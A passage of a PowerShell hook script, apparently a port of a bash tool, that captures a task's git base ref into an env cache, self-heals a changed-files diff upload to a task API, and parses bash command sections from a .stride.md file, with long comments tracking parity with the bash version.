#     stays readable. Get-AttributedCommitRange mirrors attributed_commit_ranges
#     (D236 windows, the D244 purity heuristic and the D256 fixpoint over it),
#     Get-OwnedCommitSet and Convert-OwnedSetToRange mirror compute_owned_set
#     and owned_set_to_range, Test-AnotherOpenWindowExists mirrors
#     another_open_window_exists with its D273 age horizon, and the four
#     Set-Task*Record writers now have production call sites in
#     Invoke-FinalizeAfterDoing. The D273 claim stamp is written inline in
#     Invoke-FinalizeBeforeDoing, as bash writes it. Covered by test Group 24;
#     test 22r records the call-site inventory and the provenance of each value.
#     The over-report this entry used to describe - an OUTER task's snapshot
#     containing its NESTED tasks' commits - is closed on this host.
#   * The self-heal RE-capture. Invoke-SelfHealChangedFilesUpload builds a
#     snapshot only when none is on disk (a completion killed inside the
#     after_doing budget) and never re-captures over one that is already
#     there, where bash re-captures unconditionally. A snapshot on disk IS
#     the primary capture's answer; rebuilding it would re-derive against
#     retry-time state, which is the divergence D273 added persistence to
#     prevent. This is the honest remaining subset.
#     (W2103) The reason this bullet USED to give - that there was nothing to
#     replay from, because no base= or narrowed= was persisted - is gone:
#     both are written now, and the replay is ported and used.
#     (W2103) The self-heal now applies the D255 owned-set override too, gated
#     on the REPLAYED verdict rather than a live re-derivation - which is what
#     W2102 could not do and recorded as blocked. Bash applies it at the same
#     point on the same basis.
#   * (W2103) THE D268/D274 EVICTION POLICY IS NOW PORTED, moved out of NOT
#     PORTED rather than deleted so the history of the claim stays readable.
#     Select-KeptWindowRecord and Get-DeadOpenWindowId replace both count caps.
#     Open windows are never evicted by count - the only ones removed are those
#     the sweep PROVED dead, and it proves that from non-resolution ALONE. It
#     deliberately does not check ancestry or the age stamp the way
#     Test-AnotherOpenWindowExists does: ancestry is a property of where HEAD
#     points right now, so a bisect or detached checkout would make a live
#     outer's base look dead, and deleting a record is not recoverable when HEAD
#     comes back. Covered by test Group 25, whose 25c pins exactly that.
#   * (W2103) THE D273 REPLAY IS NOW PORTED TOO. Write-DiffUploadState persists
#     base= and narrowed=, Resolve-CaptureNarrowing prefers the per-task record
#     over that file (the file holds one task and is truncated on every write,
#     so an interleaved completion erases it exactly when it is needed), and
#     Invoke-ReplayNarrowingDecision replays the verdict instead of re-deriving
#     it. The self-heal now uses it, which is what the persistence is for.
#   * (W2102) CONCURRENT CACHE WRITES, filed as D282. Set-TaskRecord reads the
#     whole cache, filters one key and REWRITES the file, with no lock - and
#     W2102 gave it production call sites that span the whole after_doing gate,
#     so a claim landing between the read and the rename is now lost wholesale.
#     (W2106) THIS ENTRY USED TO SAY "bash is not exposed: its record writers
#     APPEND". That is FALSE and is corrected rather than deleted. All four
#     bash record writers (stride-hook.sh:1362, :1436, :1894, :2597) pipe
#     `grep -v "^KEY="` into write_env_cache, which is mktemp -> cat -> mv -f
#     (:1238-1262) - the same unlocked read-filter-rewrite. The only genuine
#     `>> "$ENV_CACHE"` is the awk-failure fallback at :3686. So D282 is a
#     SHARED exposure, not a ps1-only one, and the claim that closing it moves
#     the implementations closer together was resting on a difference that does
#     not exist. The dominant outcome is still safe (the reverted cache carries
#     the previous window's OWNER or _UNPROVEN, so the base is refused and an
#     empty snapshot is uploaded), and the residue is still a cache whose
#     identity lines name the PREVIOUS task - on both executors.
#   * (W2102) One DELIBERATE DIVERGENCE in the retention re-emit. Bash carries
#     head/owned across a rewrite as raw lines out of select_kept_window_records;
#     Get-CarriedWindowRecordLine carries all four families through
#     Read-TaskRecord + ConvertTo-ShSingleQuoted instead, because that selector
#     is not ported and because D280's rule is that no raw line enters a
#     rewrite. A malformed head/owned value is therefore DROPPED here and KEPT
#     by bash. Fail-closed direction, and it self-heals on the next window.
#   * (W2106) WHAT IS LEFT, at the close of G413, so this list can be read as
#     finished rather than merely long. The capture, attribution, eviction and
#     replay machinery is ported and covered. Three things are NOT, and none
#     of them can be closed from this host. ONE OF THE THREE SINCE HAS BEEN,
#     and is kept here marked rather than removed, because a list that only ever
#     grows is a list nobody trusts:
#       - [CLOSED by D277] THE 7-ONLY -SkipHttpErrorCheck, at BOTH
#         Invoke-WebRequest call sites — Invoke-ChangedFilesUpload and
#         Invoke-AfterGoalDetectionViaApi. The first meant a native-Windows run
#         WROTE a snapshot and still could not PUT one. The SECOND is easy to
#         miss and was: that call sits under `catch { return }`, so on 5.1 the
#         D119 after_goal detection guarantee degraded to a SILENT no-op on
#         every run. Two consequences, one parameter, and the reason "Windows
#         parity" must not be claimed unqualified. The parameter is gone from
#         both sites; test group 30 fails if it — or any other parameter ON ITS
#         DENYLIST, written plainly or through an alias — returns anywhere in
#         hooks/*.ps1 or scripts/*.ps1. Extending that denylist is how a
#         newly-learned parameter gets pinned; it is not a check that knows
#         every 7-only parameter there is. No line numbers are cited here on purpose — the two this entry used to name
#         had both drifted onto unrelated code by the time D277 was worked.
#       - RUNTIME VERIFICATION ON A REAL 5.1 HOST (D237). Every check that
#         exists here is STATIC: scripts/check-ps1-compat.sh reads syntax and
#         cmdlet names, and the ps1 suite runs on pwsh 7. Neither executes this
#         file under powershell.exe. The verified blind spots are listed in
#         README.md under "What this gate cannot see" - D277 was found by
#         reading, not by a red gate, which is the proof that reading is what
#         has been doing this job.
#       - refused_base=yes, unported at both write sites (see the parity note
#         in test-stride-hook.ps1's Group 24 ledger). Diagnostic only.
#       - (D289) THE POST-WRITE EXPORTS ARE GATED HERE AND UNCONDITIONAL IN
#         BASH. This side skips the five TASK_BASE_REF* process exports and
#         Write-DirtyBaseline when the rewrite does not commit; bash pipes into
#         `write_env_cache || true` and exports regardless. For the splitter
#         throw the two agree - bash returns early on _rebuild_ok=0 - so the
#         divergence is the plain write-failure and swap-refusal cases only, and
#         it runs FAIL-CLOSED: this side declines to assert a trusted, owned
#         base it did not persist, where bash asserts one. Listed because the
#         instruction below is to list, not because the direction is in doubt.
# Keep this list honest and specific. Every blanket parity claim this comment
# has ever made was false within one release.
function Invoke-FinalizeBeforeDoing {
    if ($HookName -ne 'before_doing') { return }
    $baseRef = ''
    try {
        $rev = & git -C $ProjectDir rev-parse HEAD 2>$null
        if ($LASTEXITCODE -eq 0 -and $rev) { $baseRef = ($rev | Out-String).Trim() }
    } catch {
        $baseRef = ''
    }
    if (-not $baseRef) { return }
    try {
        # TASK_BASE_REF_TRUSTED marks a base written by THIS post-before_doing
        # capture (the task branch point by construction) — the bash twin's
        # resolve_snapshot_base skips its branch-point rule for marked bases.
        # (D226) An owner stamp and a per-task record ride alongside the shared
        # keys, and earlier tasks' records are carried across, so a nested
        # claim cannot make an outer task's anchor unrecoverable.
        #
        # Stamped ONLY when this call's own response proved the identity (see
        # the gate in the claim block). Withholding costs nothing: the task
        # falls back to the shared TASK_BASE_REF, which on its own claim is
        # genuinely its own base. Stamping from an unproven identity is what
        # makes the refusal fire on the wrong side.
        $owner = ''
        $ownerKey = ''
        if ($script:TaskIdentityRefreshed) {
            $owner = $script:TaskOwnerId
            if ($owner) {
                # (D269) Digits-only, mirroring the bash twin's task_record_key.
                # The -replace below is NOT injective: two ids differing only in
                # punctuation ('42-x' and '42.x') both become '42_x' and would
                # SHARE a per-task record, letting one task's completion consume
                # another's. A task id is an integer -- documented in
                # docs/api/get_tasks.md and enforced by the schema's default
                # Ecto integer primary key -- so refusing a non-integer removes
                # the collision at its source rather than re-encoding around it.
                # Refusing means writing no per-task record, which degrades to
                # the shared-base path exactly as a reserved word does.
                # The per-task keys share a namespace with the TRUSTED, OWNER
                # and UNPROVEN markers; an id sanitizing to one would set it
                # from data. Unreachable for a digits-only id, kept because it
                # is what keeps this safe if the id rule is ever widened.
                # (D269) UNPROVEN was missing from this guard while the bash
                # twin has excluded it since D226 -- a divergence the shared
                # namespace made invisible.
                # (W2101) All three steps now come from Get-TaskRecordKey, which
                # returns '' for exactly the cases this block returned no key
                # for. Same inputs, same outputs; one copy instead of two.
                $ownerKey = Get-TaskBaseRefKey -TaskId $owner
            }
            if (-not $ownerKey) { $owner = '' }
        }
        # (D289) Under the compare-and-swap. This read and the write at the end
        # of the block are separated by the whole preserve/evict/re-emit build,
        # and Invoke-FinalizeBeforeDoing runs at claim time - exactly when a
        # second agent's record write is most likely to land. Retrying re-runs
        # the selector against the concurrent writer's cache, so its records are
        # carried across the rebuild rather than replaced by it.
        $finalizeWrote = Invoke-EnvCacheRewrite -What 'the claim base-ref capture' -Build {
        param($before)
        $preserved = @()
        $records = @()
        if ($null -ne $before) {
            # (D280 r2) Pass-through re-emit — Get-EnvCacheLine, not Get-Content.
            $g280recsF = Split-EnvCacheRecord
            if (-not $g280recsF.Ok) { throw 'env cache ends inside a quoted value' }
            $existing = @($g280recsF.Records)
            $preserved = @($existing | Where-Object {
                $_ -notmatch '^TASK_BASE_REF=' -and
                $_ -notmatch '^TASK_BASE_REF_TRUSTED=' -and
                $_ -notmatch '^TASK_BASE_REF_OWNER=' -and
                $_ -notmatch '^TASK_BASE_REF_UNPROVEN=' -and
                $_ -notmatch '^TASK_BASE_REF_[A-Za-z0-9_]+=' -and
                # (W2102) The four partner families are excluded here because
                # Get-CarriedWindowRecordLine below RE-EMITS them. Leaving them
                # in $preserved as well would write each record twice - the
                # passthrough copy and the re-emitted one - and a duplicate
                # record is not harmless: last-match-wins means the two copies
                # must agree forever, and the passthrough copy is exactly the
                # raw line the re-emit exists to avoid trusting.
                $_ -notmatch '^TASK_HEAD_REF_[A-Za-z0-9_]+=' -and
                $_ -notmatch '^TASK_OWNED_[A-Za-z0-9_]+=' -and
                $_ -notmatch '^TASK_BASE_AT_[A-Za-z0-9_]+=' -and
                $_ -notmatch '^TASK_NARROWED_[A-Za-z0-9_]+='
            })
            # (W2103/D268+D274) Per-window eviction, replacing the tail-19
            # cap. $ownerKey is RESERVED: this branch appends a fresh base
            # record for the completing task itself, so the selector both
            # excludes that line and drops its sweep threshold by one - the
            # same reserved-slot arithmetic the old cap expressed as 19
            # rather than 20.
            $records = @(Select-KeptWindowRecord -ReserveKey $ownerKey)
        }
        # (D280) Quoted for parity with the bash twin, which sq_escapes all five
        # of these — including TASK_BASE_REF_TRUSTED, which it writes as the
        # quoted literal '1'. These values are locally derived rather than
        # server-supplied ($baseRef is `git rev-parse HEAD`, $owner is gated to
        # digits), so this is the lowest-risk of the three write sites. It is
        # quoted anyway because the acceptance criterion is that EVERY writer
        # escapes: an unescaped writer left in place is the next reader's
        # counter-example, and a rule with one exception stops being checkable.
        # $preserved and $records are raw lines already on disk — passed through
        # verbatim, never re-escaped.
        # (W2102) Partner records for every surviving window, re-emitted. Self's
        # base is already dropped via $ownerKey, so self's partners drop with it
        # automatically. On the unproven path ($ownerKey empty) self's verdict
        # survives - the deliberate trade bash documents at the same point.
        $newLines = $preserved + $records +
            (Get-CarriedWindowRecordLine -BaseRecordLine $records) +
            ("TASK_BASE_REF=" + (ConvertTo-ShSingleQuoted -Value $baseRef)) +
            ("TASK_BASE_REF_TRUSTED=" + (ConvertTo-ShSingleQuoted -Value '1'))
        if ($ownerKey) {
            $newLines = $newLines +
                ("TASK_BASE_REF_OWNER=" + (ConvertTo-ShSingleQuoted -Value $owner)) +
                ("$ownerKey=" + (ConvertTo-ShSingleQuoted -Value $baseRef))
            # (W2102/D273) Stamp this window's OPEN TIME next to the base it
            # dates, from the same validated owner id. Test-AnotherOpenWindow-
            # Exists ages a record out by this stamp rather than by the base
            # commit's committer time, because committer time measures when the
            # repo last moved, not when the claim happened - a task claiming on
            # an already-old HEAD would read as abandoned from its first nested
            # completion onward, silently disabling the narrowing in the common
            # case. An unstampable clock leaves NO line, which the predicate
            # reads as dead: the safe direction.
            #
            # Written INLINE rather than through Set-TaskBaseAtRecord, mirroring
            # bash, which also emits it inline here. The writer re-reads and
            # rewrites the cache file, and this block is mid-construction of the
            # very array about to be written - calling it here would write the
            # file twice and race its own output.
            $atKey = Get-TaskBaseAtKey -TaskId $owner
            if ($atKey) {
                $epochStart = New-Object DateTime 1970, 1, 1, 0, 0, 0, ([DateTimeKind]::Utc)
                $atNow = [string][int64][math]::Floor(([DateTime]::UtcNow - $epochStart).TotalSeconds)
                if ($atNow -match '^[0-9]+\z') {
                    $newLines = $newLines + ("$atKey=" + (ConvertTo-ShSingleQuoted -Value $atNow))
                }
            }
        } else {
            # (D226) Marks a base written without a provable owner, so a later
            # completion can tell it apart from a pre-fix cache. Mirrors the
            # bash twin's TASK_BASE_REF_UNPROVEN.
            # (D280) Quoted, like the twin's `echo "TASK_BASE_REF_UNPROVEN='1'"`.
            $newLines = $newLines + ("TASK_BASE_REF_UNPROVEN=" + (ConvertTo-ShSingleQuoted -Value '1'))
        }
        return @($newLines)
        }
        # (D289) GATED ON THE WRITE, and this is a control-flow regression the
        # refactor introduced rather than a new nicety. Before D289 the
        # splitter's `throw 'env cache ends inside a quoted value'` propagated
        # to this function's catch and skipped BOTH the exports below and the
        # dirty baseline; the helper now swallows that throw, so without this
        # gate execution would continue and assert a TRUSTED, OWNED base into
        # the process environment that was never persisted - while the cache
        # still holds the concurrent writer's anchor, or the previous window's.
        # The same applies to the two refusal outcomes the helper added: swap
        # exhaustion and an unreadable cache.
        #
        # Downstream this failed closed rather than open (Resolve-TaskSnapshotBase
        # refuses on an owner mismatch or an UNPROVEN marker, so the loser gets
        # an empty snapshot rather than another task's diff), which is why it is
        # a low finding and not a high one. It is still a process asserting a
        # base it did not write, and the gate costs one branch.
        if (-not $finalizeWrote) {
            [Console]::Error.WriteLine('stride-hook: the env-cache base capture did not commit; not exporting a trusted base for this process')
            return
        }
        [System.Environment]::SetEnvironmentVariable('TASK_BASE_REF', $baseRef, 'Process')
        [System.Environment]::SetEnvironmentVariable('TASK_BASE_REF_TRUSTED', '1', 'Process')
        if ($ownerKey) {
            [System.Environment]::SetEnvironmentVariable('TASK_BASE_REF_OWNER', $owner, 'Process')
            [System.Environment]::SetEnvironmentVariable($ownerKey, $baseRef, 'Process')
            [System.Environment]::SetEnvironmentVariable('TASK_BASE_REF_UNPROVEN', $null, 'Process')
        } else {
            [System.Environment]::SetEnvironmentVariable('TASK_BASE_REF_UNPROVEN', '1', 'Process')
            [System.Environment]::SetEnvironmentVariable('TASK_BASE_REF_OWNER', $null, 'Process')
        }
        # (W1457→D142) The dirty baseline moves with the base capture:
        # post-pull paths hashed against the post-pull base, so the exclusion
        # set and the diff anchor can never disagree.
        Write-DirtyBaseline -BaseRef $baseRef
    } catch {
        # Best-effort — a failed rewrite must never block the hook.
    }
}

# (W1094) Self-heal for the changed_files upload — mirror of
# stride-hook.sh's self_heal_changed_files_upload. The after_doing gate can
# burn the whole 600s hook budget, killing the process before or during the
# snapshot PUT — or the PUT itself returned non-2xx. before_review
# (PostToolUse on the same completion curl) runs on a FRESH budget, so it
# verifies the recorded outcome and re-PUTs the on-disk snapshot when no
# healthy upload is on record for the current task. Best-effort: never
# throws, never changes the hook's exit semantics.
#
# (W2100) It BUILDS a snapshot when none is on disk — the case where the
# after_doing gate was killed before the capture ran. It deliberately does NOT
# re-capture over an existing snapshot, unlike the bash twin.
#
# (W2103) THE REASON FOR THAT CHANGED, and the old one is corrected here rather
# than left standing: this header used to say Write-DiffUploadState recorded no
# base= or narrowed= line to replay from. It does now, and the body below reads
# narrowed= and replays it. What remains unported is only the RE-capture over an
# EXISTING snapshot — a snapshot already on disk is the primary capture's answer
# for a window that has since moved on, and rebuilding it here would re-derive
# against retry-time state rather than replay a capture-time fact.
# Build-if-absent stays the honest subset.
function Invoke-SelfHealChangedFilesUpload {
    if ($HookName -ne 'before_review') { return }
    # (W2993) A no-review task never uploads, so there is nothing to heal - and
    # without this gate the missing state file (after_doing skipped the PUT on
    # purpose) would read as a failed upload and send the diff here instead.
    $snapshotPath = Join-Path $ProjectDir '.stride-changed-files.json'
    # (D127) Prefer the task id from the /complete URL over the env-cache TASK_ID
    # so the self-heal re-PUTs to the CORRECT task even after a stale claim.
    $taskId = Get-TaskIdFromCommand -CommandText $Command
    if (-not $taskId) { $taskId = [System.Environment]::GetEnvironmentVariable('TASK_ID', 'Process') }
    if (-not $taskId) { return }
    # (W2993) Checked once the target task is known, so a flag that belongs to
    # another task never suppresses this one's heal.
    if (Test-TaskSkipsDiffUpload -TaskId $taskId) { return }

    # Healthy 2xx recorded for THIS task → do not re-upload (snapshot
    # semantics anchor at after_doing time; avoid pointless API load).
    # Missing file, different task id, or non-2xx/empty code → retry.
    $stateFile = Join-Path $ProjectDir '.stride-diff-upload-state'
    $stateTask = ''
    $stateCode = ''
    $stateNarrowed = ''
    $stateBase = ''
    if (Test-Path $stateFile) {
        try {
            foreach ($line in Get-Content -Path $stateFile -Encoding UTF8) {
                if ($line -match '^task_id=(.*)$' -and -not $stateTask) { $stateTask = $Matches[1] }
                if ($line -match '^http_code=(.*)$' -and -not $stateCode) { $stateCode = $Matches[1] }
                # (W2103/D273) The persisted verdict, the resolver's SECOND
                # source behind the per-task record. GATED ON task_id BELOW -
                # the file holds ONE task and is truncated on every write, so an
                # interleaved completion leaves ANOTHER task's verdict here.
                # Replaying that would narrow a window whose verdict was never
                # computed, or widen one that was. bash gates the same read on
                # the same terms.
                if ($line -match '^narrowed=(.*)$' -and -not $stateNarrowed) { $stateNarrowed = $Matches[1] }
                # (W2103) The base the primary capture anchored at, read and
                # gated on exactly the same terms as the verdict beside it. Not
                # consumed as a revision on THIS side - it is carried through
                # the truncating write below so the record survives the retry.
                if ($line -match '^base=(.*)$' -and -not $stateBase) { $stateBase = $Matches[1] }
            }
        } catch {
            # Unreadable state degrades to "retry".
        }
    }
    # Only a record for THIS task may speak for this capture. Dropping a
    # foreign verdict leaves $stateNarrowed empty, which Resolve-CaptureNarrowing
    # reports as "no verdict on record" and the replay turns into a live check -
    # the documented fall-through, and the safe answer.
    if ($stateTask -ne $taskId) { $stateNarrowed = ''; $stateBase = '' }
    if ($stateTask -eq $taskId -and $stateCode -match '^2') { return }

    $auth = Read-HeartbeatAuth
    $apiBase = $auth.Url
    $token = $auth.Token
    if (-not $apiBase -or -not $token) { return }

    # (W2100) Build only when nothing is on disk — the after_doing gate was
    # killed before its capture ran. An existing snapshot is left byte-for-byte
    # alone; see this function's header for why re-capturing here would be
    # worse than not.
    # (W2103/D273) Declared BEFORE the conditional build so the state write at
    # the end of this function is defined on EVERY path. The build below runs
    # only when nothing is on disk; on the ordinary retry path - a snapshot
    # already exists and is left byte-for-byte alone - there is no fresh base or
    # verdict to derive, so both are seeded from what the file already held.
    # THE WRITE AT THE END TRUNCATES, so seeding with '' would not "leave the
    # record alone" - it would DELETE the base the primary capture persisted,
    # on the one path that never computes a replacement. It is consumed as well
    # as carried: the build path below PREFERS it over re-resolving, which is
    # bash's ordering and is there because re-resolving after the section's own
    # `git push` can make a correct base look stale and recompute to HEAD - an
    # EMPTY snapshot (D142). Both executors share this file, so losing the
    # record on a ps1 retry would hand a later bash retry the same emptying.
    $healBase = $stateBase
    $healNarrowed = $stateNarrowed
    if (-not (Test-Path -LiteralPath $snapshotPath -PathType Leaf)) {
        # Only build where there is something to capture FROM. Outside a git
        # repo the build can only ever produce '[]', and writing then uploading
        # that would be fabricating an empty answer for a question we cannot
        # ask — it would also overwrite whatever the server already holds. With
        # no repo and no snapshot there is nothing to heal, so return exactly as
        # this function did before the build step existed.
        $inRepo = $false
        if (Get-Command git -ErrorAction SilentlyContinue) {
            & git -C $ProjectDir rev-parse --verify --quiet HEAD 2>$null | Out-Null
            if ($LASTEXITCODE -eq 0) { $inRepo = $true }
        }
        if (-not $inRepo) { return }

        # (W2103) BASH'S ORDERING, adopted rather than approximated: the base
        # THIS task persisted wins over re-resolving. Re-resolving here re-judges
        # against origin refs the after_doing section's own `git push` may have
        # moved, so a correct base can look stale and recompute to HEAD - an
        # EMPTY snapshot (D142). It also decides the refusal: a persisted base is
        # this task's own by construction (the read is gated on task_id), so
        # D226's foreign-owner guard has nothing to protect against on that
        # branch, and the refusal is reachable only where bash reaches it -
        # when no base is on record at all. That is what makes $healBase
        # correct on the refusal branch WITHOUT an explicit clear: it can only
        # be '' there, because a non-empty $stateBase would have taken the other
        # branch. The trust guard is deliberately NOT re-run on the persisted
        # base, exactly as bash does not re-run it.
        $healRefused = $false
        if (-not $stateBase) {
            $sel = Resolve-TaskSnapshotBase -TaskId $taskId
            $healRefused = [bool]$sel.Refused
            if (-not $healRefused) { $healBase = Resolve-SnapshotBaseTrust -Base $sel.Base }
        }
        $healSnapshot = '[]'
        # (W2103/D273) The verdict this retry actually APPLIED - hoisted OUT of
        # the non-refused branch. bash initialises _retry_narrowed=no outside
        # every branch and writes BOTH carriers unconditionally, so a refusal
        # records 'no'. Leaving the initialiser inside made the refusal path
        # carry the REPLAYED value into the state write while never touching the
        # per-task record at all - a record claiming 'yes' over a snapshot that
        # is '[]', which is narrowed by nothing. The two carriers could then
        # disagree with each other AND with the upload.
        $healApplied = 'no'
        if (-not $healRefused) {
            # (W2102) Attribute here too. bash's equivalent states that
            # attribution belongs to EVERY non-refused path, not just the
            # base-selection branch, and unlike the narrowing REPLAY this needs
            # no persisted state - the engine takes only a base and a task id.
            # Passing '' here left the one path that can still build a snapshot
            # (before_review, nothing on disk) absorbing nested children's
            # commits: the exact over-report this task closes everywhere else.
            # $healBase is already resolved above: the persisted base verbatim,
            # or the trust-guarded selection when nothing was persisted.
            $healRanges = ''
            try { $healRanges = Get-AttributedCommitRange -OwnBase $healBase -SelfTaskId $taskId }
            catch { $healRanges = '' }
            # (W2103/D273) REPLAY the capture-time verdict rather than
            # re-deriving it. This is what the persistence above is for: the
            # retry's view of which windows are open is not the capture's view,
            # so a live re-derivation can narrow a window whose verdict was
            # never computed. The per-task record is preferred over the state
            # file because the file holds one task and is truncated on every
            # write, so an interleaved completion erases it exactly when it is
            # needed. Only when NOTHING is on record does this fall through to
            # a live check - which is the documented older-state-file case.
            $healNarrowed = Resolve-CaptureNarrowing -TaskId $taskId -StateValue $stateNarrowed
            # THE DURABLE RECORD, not the process-local script state. This
            # function runs in the before_review invocation - a DIFFERENT
            # PROCESS from the after_doing one that computed the owned set - so
            # $script:SnapOwnedRecorded is always $false here and gating on it
            # made this whole block unreachable in production. bash reads
            # task_owned_for for exactly that reason: the record survives across
            # processes, the variable does not.
            $healOwnedSet = ''
            $healOwnedRec = Get-TaskOwnedRecord -TaskId $taskId
            if ($healOwnedRec.Found) { $healOwnedSet = $healOwnedRec.Value }
            # The verdict PERSISTED below is the one actually APPLIED, not the
            # one replayed. Default 'no'; 'yes' only once the owned range really
            # resolved AND the replay said narrow. A replayed 'yes' whose range
            # comes back empty uploads WIDE, so recording 'yes' there would make
            # the record false about the snapshot the server now holds - and the
            # next reader would replay that falsehood. bash draws the same
            # distinction at the same point.
            if ($healOwnedSet -and $healOwnedSet -ne $script:StrideOwnedOverflow) {
                $healOwnedRange = Convert-OwnedSetToRange -Set $healOwnedSet
                if ($healOwnedRange -and (Invoke-ReplayNarrowingDecision -Narrowed $healNarrowed -TaskId $taskId)) {
                    $healRanges = $healOwnedRange
                    $healApplied = 'yes'
                }
            }
            try { $healSnapshot = Build-ChangedFilesSnapshot -Base $healBase -OwnRanges $healRanges }
            catch { $healSnapshot = '[]' }
        }
        # BOTH VERDICT carriers, as bash does, and on EVERY build path including
        # the refusal: the state file below, and the durable per-task record
        # here. Leaving the record stale would let a later reader prefer a
        # verdict that no longer describes any capture.
        #
        # Not all THREE things bash writes on the refusal branch: it also
        # appends `refused_base=yes` (stride-hook.sh:2410 and :2756), which this
        # port has never written. Deliberately unported and recorded here and in
        # the parity note rather than left for the next reader to re-derive:
        # nothing in either executor or either suite reads it, so it is a
        # diagnostic breadcrumb for a human reading the state file, and adding a
        # write at two sites is not this task's scope. Whoever ports it should
        # do both sites at once - one stamped and one not is worse than neither.
        $healNarrowed = $healApplied
        if ($taskId) { $null = Set-TaskNarrowedRecord -TaskId $taskId -Value $healApplied }
        Write-ChangedFilesSnapshot -Json $healSnapshot
    }

    $httpCode = Invoke-ChangedFilesUpload -TaskId $taskId -ApiBase $apiBase -Token $token
    # (W2103/D273) Carry base= and narrowed= THROUGH the self-heal's own write.
    # This write TRUNCATES the file, so omitting them here would drop the very
    # lines the replay depends on - the retry would persist a state that has
    # forgotten its own verdict, and a later reader would fall through to a live
    # re-derivation. bash re-appends narrowed= at the same point for the same
    # reason. $healNarrowed is the verdict this retry REPLAYED, not a fresh
    # derivation, so persisting it keeps the capture-time fact intact.
    Write-DiffUploadState -TaskId $taskId -HttpCode $httpCode `
        -Base $healBase -Narrowed $healNarrowed
    # (W1658) before_review is the LAST retry. A non-2xx here means the diff is
    # definitively lost for this task — surface it loudly (distinct from the
    # per-attempt warning) and mark the state file unresolved so the failure is
    # actionable and never silently swallowed. A later successful PUT overwrites
    # the state file, clearing the mark.
    if ($httpCode -notmatch '^2') {
        [Console]::Error.WriteLine("stride-hook: CHANGED_FILES UPLOAD UNRESOLVED for task $(ConvertTo-PrintableForLog -Value $taskId) (HTTP $httpCode) after the before_review retry — the review will show NO file diffs. Re-run the changed_files PUT to recover.")
        # Best-effort: a failed marker write must never block the hook.
        $null = Write-StrideStateFile -Dest (Join-Path $ProjectDir '.stride-diff-upload-state') -Text "unresolved=yes`n" -Append
    }
}

# Parse and execute one .stride.md hook section. Takes the section name
# (e.g. "before_doing", "after_goal") and returns 0 on no-op (missing
# section or empty commands) / all-success, or 2 on first failure.
# Emits the same structured success/failed JSON shape as the original
# inline block — `$Section` is substituted for what used to be the
# global `$HookName`. Reuses Invoke-FinalizeAfterDoing which gates
# internally on the GLOBAL `$HookName`, so calling this for "after_goal"
# does NOT re-trigger the after_doing snapshot PUT.
# (W1456) Shell-semantics line-continuation check for the bash-section
# parser — mirror of line_continues in stride-hook.sh. Returns $true when
# the LOGICAL line ends in a backslash that escapes the newline: unescaped
# and not inside single quotes. Inside single quotes a backslash is a
# literal character; a trailing `\\` is an escaped backslash, not a
# continuation. Callers pass the accumulated logical line so quote state
# carries across joins.
function Test-LineContinues {
    param([string]$Line)

    $i = 0
    $state = 'none'
    while ($i -lt $Line.Length) {
        $c = $Line[$i]
        if ($state -eq 'single') {
            if ($c -eq "'") { $state = 'none' }
            $i++
        } elseif ($c -eq '\') {
            if (($i + 1) -eq $Line.Length) { return $true }
            $i += 2
        } elseif ($state -eq 'double') {
            if ($c -eq '"') { $state = 'none' }
            $i++
        } else {
            if ($c -eq "'") { $state = 'single' }
            elseif ($c -eq '"') { $state = 'double' }
            $i++
        }
    }
    return $false
}

function Invoke-StrideSection {
    param([string]$Section)

    $rawContent = Get-Content $StrideMd -Raw -Encoding UTF8
    $rawContent = $rawContent -replace "`r`n", "`n"
    $sectionLines = $rawContent -split "`n"

    # (D228) Reset PER CALL, not per script. Several sections run in one
    # invocation — before_review then after_goal — so a flag left set by an
    # earlier non-empty section would make a later EMPTY one look like it ran.
    # That is exactly how the first attempt at this failed its own test.
    $script:LastSectionRanCommands = $false

    $secCommands = ''
    $secFound = $false
    $secCapture = $false

    foreach ($rawLine in $sectionLines) {
        $line = $rawLine.TrimEnd("`r")

        if ($line -match '^## (.+)$') {
            if ($secFound) { break }
            $heading = $Matches[1].TrimEnd()
            if ($heading -eq $Section) { $secFound = $true }
            continue
        }

        if ($secFound) {
            if ($line -match '^```bash') {
                $secCapture = $true
                continue
            }
            if ($line -match '^```') {
                if ($secCapture) { break }
                continue
            }
            if ($secCapture) {
                $secCommands += $line + "`n"
            }
        }
    }

    if (-not $secCommands.Trim()) {
        Invoke-FinalizeAfterDoing
        # (D228) Leaves $script:LastSectionRanCommands false — this returns 0
        # WITHOUT running anything, and callers must be able to tell that apart
        # from a genuine ran-and-passed 0. The bash twin distinguishes the two
        # by output presence, which is unavailable here because the JSON goes
        # straight to the host stream.
        return 0
    }
    $script:LastSectionRanCommands = $true

    # (W1456) Join backslash-continued physical lines into logical lines
    # first (the backslash-newline pair is removed, per shell semantics);
    # trimming and comment/blank skipping apply to logical lines AFTER
    # joining. Mirror of the stride-hook.sh loop.
    $secCmdList = @()
    $secPending = ''
    foreach ($cmd in ($secCommands -split "`n")) {
        $cmd = $cmd.TrimEnd("`r")
        if ($secPending) {
            $cmd = $secPending + $cmd
            $secPending = ''
        } else {
            # Comments never continue: '#' lexes to end-of-line in shell,
            # so a trailing backslash on a standalone comment line is inert
            # — skip it here so it cannot swallow the next command.
            if ($cmd.TrimStart().StartsWith('#')) { continue }
        }
        if (Test-LineContinues -Line $cmd) {
            $secPending = $cmd.Substring(0, $cmd.Length - 1)
            continue
        }
        $trimmedCmd = $cmd.TrimStart()
        if (-not $trimmedCmd) { continue }
        if ($trimmedCmd.StartsWith('#')) { continue }
        $secCmdList += $trimmedCmd
    }
    # Trailing backslash on the section's last line — emit the accumulated
    # command with the marker already stripped; never hang or drop it.
    if ($secPending) {
        $trimmedCmd = $secPending.TrimStart()
        if ($trimmedCmd -and -not $trimmedCmd.StartsWith('#')) {
            $secCmdList += $trimmedCmd
        }
    }

    if ($secCmdList.Count -eq 0) {
        Invoke-FinalizeAfterDoing
        return 0
    }

    Set-Location $ProjectDir

    # (W2102/D255) Anchor the owned-commit delta: HEAD BEFORE the first section
    # command runs. after_doing only - after_goal reuses this function and must
    # stay inert.
    if ($HookName -eq 'after_doing') {
        $script:SnapOwnedH0 = ''
        try {
            $h0 = (& git -C $ProjectDir rev-parse HEAD 2>$null)
            if ($LASTEXITCODE -eq 0 -and $h0) { $script:SnapOwnedH0 = ([string]$h0).Trim() }
        } catch { $script:SnapOwnedH0 = '' }
    }

    # Early per-file diff snapshot upload (W1093 parity, ported in W1095) —
    # the after_doing section runs the full quality gate, and the 600s hook
    # timeout can kill this process mid-loop, silently losing the diff
    # upload. PUT the snapshot BEFORE the first command executes; the
    # post-loop call below is KEPT as a refresh once the gate succeeds. A
    # bare call is safe: Invoke-FinalizeAfterDoing gates internally on the
